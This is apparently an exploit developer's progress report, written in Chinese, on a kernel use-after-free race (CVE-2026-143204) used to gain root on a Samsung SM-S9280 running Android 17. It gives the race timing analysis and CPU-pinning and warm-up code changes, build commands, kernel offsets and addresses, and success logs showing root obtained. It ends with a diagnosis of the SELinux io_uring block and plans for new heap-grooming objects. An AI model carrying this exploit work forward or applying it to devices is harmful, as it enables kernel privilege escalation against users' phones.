# CVE-2026-143204 (UAR) — SM-S9280 EZJ1：root gate 已打通，Stage A 被 Android 17 的 `shell_block_io_uring` 阻断

日期：2026-12-17  
设备：SM-S9280（e3q）`S9280ZHS6EZJ1`  
内核：`6.1.162-android14-11-34343818-abS9280ZHS6EZJ1`  
环境：Android 17 / One UI 9，arm64，39-bit VA，4KB 页，`CONFIG_CFI_CLANG=y`（Enforcing）、`CONFIG_LTO_NONE=y`、`CONFIG_RANDOMIZE_BASE=y`、`CONFIG_ARM64_PTR_AUTH=y`

## 1. 结论

1. **原始 288 次尝试失败不是内核缺少该漏洞，也不是 6.1 的 TCP 语义不同。** 6.1.162 的 UAR 路径与 5.10 一致，修复 `unhashed_state` 不存在。
2. **真正的失败原因是时序**：`net.core.optmem_max=20480` 把 classic-BPF 延迟限制在约 20–27µs；而 `morph` 之后建立 V/Q 新连接并把 V 包排入 victim 的 OOO 队列最少需要约 91µs（中位数约 119µs）。child 在 V 入队之前就被 clone，`victim_rmem` 保持 1344（单个 64 字节 OOO skb 的 truesize），所以 root gate 永远不过。
3. **让 root gate 通过的改动**：把 old 线程绑到慢核 CPU0（拉长过滤器/延迟），morph 绑 CPU2，V/Q 绑最空闲的快核 CPU6/7；编译时启用 `PHONE_WARM`（每次尝试前在 V/Q CPU 上预热 50ms，拉高频率）；并在 `old_joined` 后、读取 `TCP_INFO`/`SO_MEMINFO` 前等待 1ms，让延迟执行的 loopback softirq/child purge 完成。
4. **已命中 root gate**：
   ```
   RACEPOST a=1 pooo=1 rmem=0 bl=0 pie=0 rme=0 root=1 mb=0 mp=0 mbr=0 mbe=0
   STEP_ROOT attempt=14 delay=104 stage=1
   ```
5. **Stage A 被 Android 17 SELinux 整体阻断 io_uring**：不仅 SQPOLL，plain `io_uring_setup(0)` 也返回 `EACCES`（重启后实测）。策略有 `(typetransition shell shell anon_inode "[io_uring]" shell_block_io_uring)`，shell 对 `shell_block_io_uring` 没有任何 allow；只有 fastbootd/logd/snapuserd/statsd 有 `io_uring` allow。`io_sq_offload_create()` 里的 `security_uring_sqpoll()` → `selinux_uring_sqpoll()` 是 SQPOLL 的第二道门。当前 Stage A 依赖 io_uring 的 `sq_creds`/`sq_data`、SQEs 映射和 16 个 `IORING_SETUP_ATTACH_WQ` ring，因此无法在 shell 域继续；把 primary 换成 plain ring 的“非 SQPOLL 改造”也走不通，因为 plain ring 同样被拒。
6. **设备已按用户明确同意于 2026-12-17 reboot**，QUARANTINE 已清除，启动正常；临时 KSU root 按预期丢失。重启后实测：`Seccomp: 0`、`getenforce` Enforcing、shell 的 plain/SQPOLL `io_uring_setup` 都返回 `EACCES`；`CONFIG_SYSVIPC` 未开启，`/dev/mqueue` 不存在。

## 2. 原始失败根因（`pooo=0` / `rme=0` / `rmem=1344`）

### 2.1 6.1.162 的 UAR 代码路径与 5.10 相同

- `tcp_v6_rcv()` 的 `TCP_NEW_SYN_RECV` 分支：`sk = req->rsk_listener`；在 `tcp_filter(sk, skb)` **之前**检查 `sk->sk_state != TCP_LISTEN`，filter 之后直接调用 `tcp_check_req()`，不再复查 listener 状态。
- `tcp_check_req()` 调用 `inet_csk(sk)->icsk_af_ops->syn_recv_sock()` → `tcp_v6_syn_recv_sock()` → `tcp_create_openreq_child()` → `inet_csk_clone_lock()` → `sk_clone_lock()`/`sock_copy()`，复制 parent 的 `out_of_order_queue`/`ooo_last_skb`。
- `tcp_create_openreq_child()` 不清空 OOO 队列。
- `inet_csk_complete_hashdance()` → `inet_csk_reqsk_queue_add()` 发现 `sk->sk_state != TCP_LISTEN` → `inet_child_forget()` → `tcp_disconnect(child)` → `skb_rbtree_purge(&tp->out_of_order_queue)` 释放 OOO skb；parent 仍持有同一节点的指针。
- 目标内核没有修复提交 `8cc3aef0cb19` 的 `unhashed_state`；6.1.162 的 `tcp_v6_rcv`/`tcp_check_req`/`tcp_create_openreq_child` 与 5.10.252 对应函数语义一致。

### 2.2 `rme` 不是 1；真实失败是 `victim_rmem=1344`

保存的 288 次日志中 **不存在** `rme=1`：

```
run.log:  grep -c "rme=1" = 0
run2.log: grep -c "rme=1" = 0
```

`rmem=4294967295` 只出现在 `usable_gate` 为假时——此时 `read_socket_meminfo()` 根本没被调用，`victim_rmem` 保持初始化值 `UINT_MAX`。真正执行 gate 读取的 `pi=1` 尝试中：

```
RACEPOST a=1 pooo=1 rmem=1344 bl=0 pie=0 rme=0 root=0
```

即 `SO_MEMINFO` **成功**（`rme=0`），返回 `rmem=1344`。`1344` 正好是一个 64 字节 V OOO skb 的 truesize；因为 child clone 时该 V skb 尚未入队，child purge 无法把它从 parent 的记账里清掉。

### 2.3 过滤器窗口 vs 连接延迟

- `net.core.optmem_max = 20480`；600 条 `SKF_AD_PAY_OFFSET` 的 classic 过滤器 attach 成功（转换后约 2400 条 eBPF 指令），620 条即 `ENOMEM`。
- 成对（0 条 vs 600 条 `PAY_OFFSET`）测量 child 创建时间：平均差约 **19–27µs**；1 字节 old payload 下平均差约 7µs、100 字节约 24µs（受系统负载影响）。即过滤器窗口 F ≈ **20–27µs**。
- `run2.log` 中 237 个成功连接尝试的 `v_send - morph` 最小值为 **91.094µs**，中位数 **119.375µs**；`q_conn_ret - morph` 最小约 29µs。即 morph 后到 V 入队至少 L ≈ **91µs**。
- 因此即使 morph 精确落在 filter 内，F 也远小于 L；child 必然在 V 入队前 clone，`pooo=1, rmem=1344`。这是 288 次无 root 的直接原因。

### 2.4 尝试过但无效/不可用的放大器

- **NLATTR**：`SKF_AD_NLATTR` 在 `skb_is_nonlinear()` 时直接返回 0；TCP 发送的数据 skb 必然 nonlinear（payload 在 page frags），无法放大。
- **eBPF 有界循环**：`bpf(BPF_PROG_LOAD)` 对 shell 返回 `EACCES`（SELinux），无法加载。
- **MOD/DIV 链**：arm64 JIT 对 `MOD K` 生成 `UDIV+MSUB`、`DIV K` 生成 `UDIV`；但每条 1 个 eBPF 指令，最多约 2500 条，实测与 600 条 PAY_OFFSET 同量级（约 15–27µs），没有数量级提升。
- **IND frag-walk**：`BPF_LD|BPF_IND` 走 `skb_copy_bits()` 遍历 frags，但每条 8 个 eBPF 指令，300 条 attach 成功，测得的额外延迟被调度噪声淹没，没有稳定收益。
- **IPI 风暴**：用 `-DPHONE_CHILD_OLD -DPHONE_MEMBARRIER -DPHONE_MPROTECT -DPHONE_OLD_HOLD` 编译，子进程 helper 以 `mprotect`/`membarrier` 打断 old CPU（run5 `mp=33`）。32 次仍 `root=0`，且留下 6 个 `distinct-old` 孤儿进程（已核对 PID/comm/PPID 后 SIGKILL）。清理逻辑已补上，但该方向未证明有效。
- **1 字节 old payload**：`send()` 约 0.7µs 就返回，child 创建在之后的 softirq（约 60µs 后）；旧实现的 `pi=1`（`old.done==0`）只是 65KB 拷贝/发送尚未返回的假阳性，并不代表 old 包还在过滤器里。

## 3. 让 root gate 通过的改动

### 3.1 CPU 绑定

`exploit/pwn_stage.c:1634-1637`：

```c
static const int old_pref[]   = { 0, 1, 2, 3, 4, 5, 6, 7 };
static const int morph_pref[] = { 2, 3, 1, 0, 4, 5, 6, 7 };
static const int v_pref[]     = { 6, 7, 4, 5, 3, 2, 1, 0 };
static const int q_pref[]     = { 7, 6, 5, 4, 3, 2, 1, 0 };
```

原值为 `old=2, morph=3, v=6, q=4`。新绑定 `old=0`（A520 小核，2.26GHz，拉长 filter 与 old send），`morph=2`，`v=6`、`q=7`（设备上最空闲的高频核，缩短握手/发包延迟）。

### 3.2 `PHONE_WARM` 预热

`uar_ubuntu_race.c` 中已有 `#ifdef PHONE_WARM` 预热代码（每次尝试前把主线程分别绑到 v_cpu/q_cpu 忙等 50ms，拉高频率）。必须用 `-DPHONE_WARM` 编译；默认 `build.sh` 不带该宏。

### 3.3 old join 后的 1ms 宽限

`exploit/uar_ubuntu_race.c:1929`：

```c
/* send() may return before the loopback softirq finishes tcp_v6_rcv(). */
busy_wait_us(1000U);
post_info_error = read_ooo_packets(victim_fd, &victim_ooo_after);
rmem_error = read_socket_meminfo(victim_fd, &victim_rmem, &victim_backlog);
```

`send()` 返回不等于 old 包的 `tcp_v6_rcv()`/`tcp_check_req()` 已在 old CPU 上完成；1ms 宽限让延迟的 softirq 和 child purge 完成，才能观察到 `rmem=0`。

### 3.4 构建命令

```sh
export ANDROID_NDK_HOME=/home/nt/项目/samsung_root_research/06_工具链/android-ndk-r29
CC=$ANDROID_NDK_HOME/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android29-clang
cd /home/nt/固件/uar_work/s24u_ezj1/exploit
$CC -static -O2 -pthread -I . -DPHONE_WARM -o pwn_stage_warm pwn_stage.c
```

（`kernel_params.h` 已按 EZJ1 填好；`pwn_stage.c:1362` 的 work2 校验已改为 `KP_IO_FALLBACK_REQ_FUNC_JT + stage_a_slide`。）

### 3.5 成功日志（`logs/run6.log`）

```
line 102: STEP attempt=14 delay=104 cpus old=0 morph=2 v=6 q=7
line 103: RACEGATE a=1 ooo=1 vd=1 ps=1 pi=1 conn=1 lbv=1 qe=0 ve=0
line 104: RACETIME a=1 old_start=441107388695371 old_end=441107389120319 old_ns=424948 morph=441107388811412 v_send=441107388908704 v_from_start=94927
line 107: RACEPOST a=1 pooo=1 rmem=0 bl=0 pie=0 rme=0 root=1 mb=0 mp=0 mbr=0 mbe=0
line 108: STEP_ROOT attempt=14 delay=104 stage=1
line 109: STEPINFO q_fd=50 victim_fd=43 aux_rx=49 q_cpu=7 pin=0 cpu=7 ti_rc=0 state=1 unacked=2 sacked=1 lost=1 retrans=1 notsent=0 snd_wnd=67584 cwnd=1 q_queued=0 rcv_ooo=0
line 110: QUARANTINE success=0 reason=cred io_uring primary setup failed; hazardous descriptors retained
```

成功尝试的时序：morph 发生在 `old_start + 116.041µs`；`v_send` 在 `morph + 97.292µs`（`q_lane.start + 94.927µs`）；`old_end` 在 `old_start + 424.948µs`，即 V 发包时 old 的 65KB `send()` 仍在进行。随后的 softirq/child purge 在 1ms 宽限内完成，`rmem` 从 1344 变为 0。

## 4. Stage A 失败：Android 17 SELinux 阻断 shell 的整个 io_uring

### 4.1 失败位置

`exploit/pwn_stage.c:1096`：

```c
primary = cred_uring_setup(IORING_SETUP_SQPOLL, 0);
if (primary < 0)
    distinct_quarantine("cred io_uring primary setup failed", false);
```

`cred_uring_setup()` 调用 `syscall(__NR_io_uring_setup, 1, &params)`。第一次失败的是 `flags = IORING_SETUP_SQPOLL`；但重启后的探针证明 **plain ring 也失败**。

### 4.2 重启后探针：plain 与 SQPOLL 都是 EACCES

一个只调用 `io_uring_setup()` 并立即 close 的小探针（`lab/uringprobe.c`）在重启后的 shell 中运行：

```
plain: fd=-1 errno=13 (Permission denied)
sqpoll: fd=-1 errno=13 (Permission denied)
```

同时确认：`uid=2000(shell)`，`getenforce=Enforcing`，`/proc/self/status` 的 `Seccomp: 0`、`Seccomp_filters: 0`。因此不是 seccomp，而是内核/SELinux 权限拒绝。`pwn_stage` 的 quarantine 消息没有打印 errno。

### 4.3 SELinux 根因：`shell_block_io_uring` anon_inode

设备策略 `/system/etc/selinux/plat_sepolicy.cil`：

```
(type shell_block_io_uring)
(roletype object_r shell_block_io_uring)
(typetransition shell shell anon_inode "[io_uring]" shell_block_io_uring)
```

即 shell 域创建名为 `[io_uring]` 的 anon_inode 时，SELinux 强制把它标成 `shell_block_io_uring`。shell 对该类型没有任何 allow；全策略中 `io_uring` 相关 allow 只有：

```
(allow fastbootd self (io_uring (sqpoll allowed)))
(allow logd self (io_uring (sqpoll allowed)))
(allow snapuserd self (io_uring (sqpoll allowed)))
(allow snapuserd ublk_control_device (io_uring (cmd)))
(allow statsd self (io_uring (sqpoll allowed)))
```

因此 `io_uring_create()` 中的 `anon_inode_getfile_secure("[io_uring]", ...)` 在创建 fd 时就被拒绝并返回 `EACCES`；这一步发生在 SQPOLL 逻辑之前，所以 **plain ring 和 SQPOLL ring 都失败**。

SQPOLL 还有第二道门：目标核 `io_sq_offload_create+0x8c`（`0xffffffc009117e64`）调用 `security_uring_sqpoll` → `selinux_uring_sqpoll`（`0xffffffc0086f49c0`）→ `avc_has_perm(state, sid, sid, class 0x60, perm 0x2, NULL)`；class `0x60` 是 `io_uring`，perm `0x2` 是 `sqpoll`。即使 anon_inode 被允许，shell 也没有 `io_uring sqpoll` allow。

### 4.4 为什么当前 Stage A 依赖 io_uring（且 plain 替代也不行）

- `io_ring_ctx` 的 `sq_creds`（偏移 408）和 `sq_data`（偏移 416）只在 `io_sq_offload_create()` 中赋值（6.1.162 `io_uring/sqpoll.c:380-381`）。plain ring 的 `sq_creds`/`sq_data` 为 NULL。
- Stage A 的 `STAGEA` 校验要求 `cred_value`（`sq_creds`）有效；`build_fake_sqes_page()` 把 `stage_a_cred + KP_CRED_FAKE_ANCHOR_OFF` 写入 fake proto 的 `KP_PROTO_FAKE_FIELD_E8_OFF`（`pwn_stage.c:613`）。
- Stage A 还要求 `cred_post_fds_made >= 16`，这些 fd 来自 `io_uring_setup(IORING_SETUP_SQPOLL | IORING_SETUP_ATTACH_WQ, primary)`（`pwn_stage.c:1286`）；`stage_a_prepare_control_page()` 对每个 ring `mmap(IORING_OFF_SQES)` 写入 fake control page。
- 即使把 primary 改成 plain ring，plain `io_uring_setup()` 同样被 `shell_block_io_uring` 拒绝，所以“非 SQPOLL plain ring 改造”的路线也被证伪。Stage A 必须换掉整个 io_uring 依赖，或解决 shell 域的 io_uring 权限。

### 4.5 5.10 / Android 17 的具体差异

- 5.10.252 `security/security.c` 没有 `security_uring_sqpoll` / `security_uring_override_creds` / `security_uring_cmd`；6.1.162 `security/security.c:2708-2719` 新增了这三个 hook。
- 5.10 的 NothingOS 策略没有 Android 17 这套 `*_block_io_uring` / `(typetransition shell shell anon_inode "[io_uring]" shell_block_io_uring)` 屏蔽。
- 因此 Nothing Phone 2 的 5.10 参考实现可以创建 io_uring；SM-S9280 的 Android 17 策略把 shell 的 io_uring 整体屏蔽。6.1.162 的 UAR TCP 逻辑本身与 5.10 相同（见 2.1），Stage A 的阻塞来自 Android 17 的 io_uring LSM/SELinux 策略，而不是 UAR 修复。

## 5. 设备当前状态

- 已在用户明确同意后执行 `adb reboot`（2026-12-17）；设备约 72s 后无线 adb 重连，`uptime` 约 1 min，启动正常。
- QUARANTINE 状态已清除：无 `pwn_stage`/`distinct-old` 进程，hazardous fd 已随重启关闭。
- 临时 KSU root 按预期丢失；当前 shell `uid=2000(shell)`，`Seccomp: 0`，SELinux Enforcing。
- 重启后探针确认 plain/SQPOLL `io_uring_setup` 均返回 `EACCES`。
- 在解决 io_uring 阻断或改换 post-UAF 方案前，不要再运行旧的 Stage A/完整 exploit（会再次 QUARANTINE）。

## 6. 下一步

1. **复现 root gate**：低负载下重跑 `pwn_stage_warm`（`REBIRTH_PASSES=1`）确认 `root=1` 可复现；这一步不需要 Stage A。
2. **Post-UAF 不再使用 io_uring**（因为 shell 的整个 io_uring 被 SELinux 屏蔽）：
   - SysV `msg_msg` 不可用：`CONFIG_SYSVIPC` 未开启，`/proc/sys/kernel/msgmax` 等不存在。
   - POSIX mqueue 也不可用：`CONFIG_POSIX_MQUEUE=y` 但 `/dev/mqueue` 不存在、未挂载；bionic NDK 没有 `mqueue.h`；`mq_open` 无法使用，且 mount 需要 `CAP_SYS_ADMIN`。
   - 因此 Ubuntu PoC 的 msg_msg 路线和 5.10 Android 的 io_uring 路线在当前 shell 都不可用。需要寻找新的“内核地址可泄露 + 用户可写内容”的对象来放置 fake sk_buff/sock/proto：
     * `sk_buff` 线性 data buffer：尝试通过 UAF 泄露 `skb->head`，用 socket send 写入 fake 对象；
     * `pipe_buffer`/pipe page：泄露 `pipe_buffer->page`，结合 vmemmap/直接映射基址计算页地址，内容由 write 控制；
     * 其他 kmalloc-2k 可控对象（size/slab/内容可控/地址可泄露）。
   - 这需要重新设计 Stage A 的 leak 与 fake page 构造，是后续主要工作量。
3. **诊断路线**：若重新获得 KSU 临时 root（重启后已丢失），可临时把 SELinux 设 permissive 或为 shell 增加 io_uring allow，验证当前 Stage A/B 参数；但这不是 uid 2000 的最终路径。
4. **域路线**：只有 fastbootd/logd/snapuserd/statsd 有 `io_uring` allow；在没有 root/其他漏洞的情况下 shell 无法域转换，不建议在这条路上投入。

## 7. 产物

- 成功日志：`/home/nt/固件/uar_work/s24u_ezj1/logs/run6.log`
- 失败基线日志：`/home/nt/固件/uar_work/s24u_ezj1/logs/run2.log`、`run.log`
- CPU 绑定补丁：`/home/nt/固件/uar_work/s24u_ezj1/docs_patches/pwn_stage_cpu_prefs.patch`
- grace/诊断补丁：`/home/nt/固件/uar_work/s24u_ezj1/docs_patches/uar_ubuntu_race_grace_diag.patch`
- 源码：`/home/nt/固件/uar_work/s24u_ezj1/exploit/{pwn_stage.c,uar_ubuntu_race.c,kernel_params.h}`
- 已构建二进制：`/home/nt/固件/uar_work/s24u_ezj1/exploit/pwn_stage_warm`
- io_uring 探针：`/home/nt/固件/uar_work/s24u_ezj1/lab/uringprobe.c`（shell 下 plain/SQPOLL 均 `EACCES`）
- 备注：SysV IPC 未启用；`/dev/mqueue` 不存在，POSIX mqueue 探针无法在设备上运行（NDK 也没有 `mqueue.h`）。
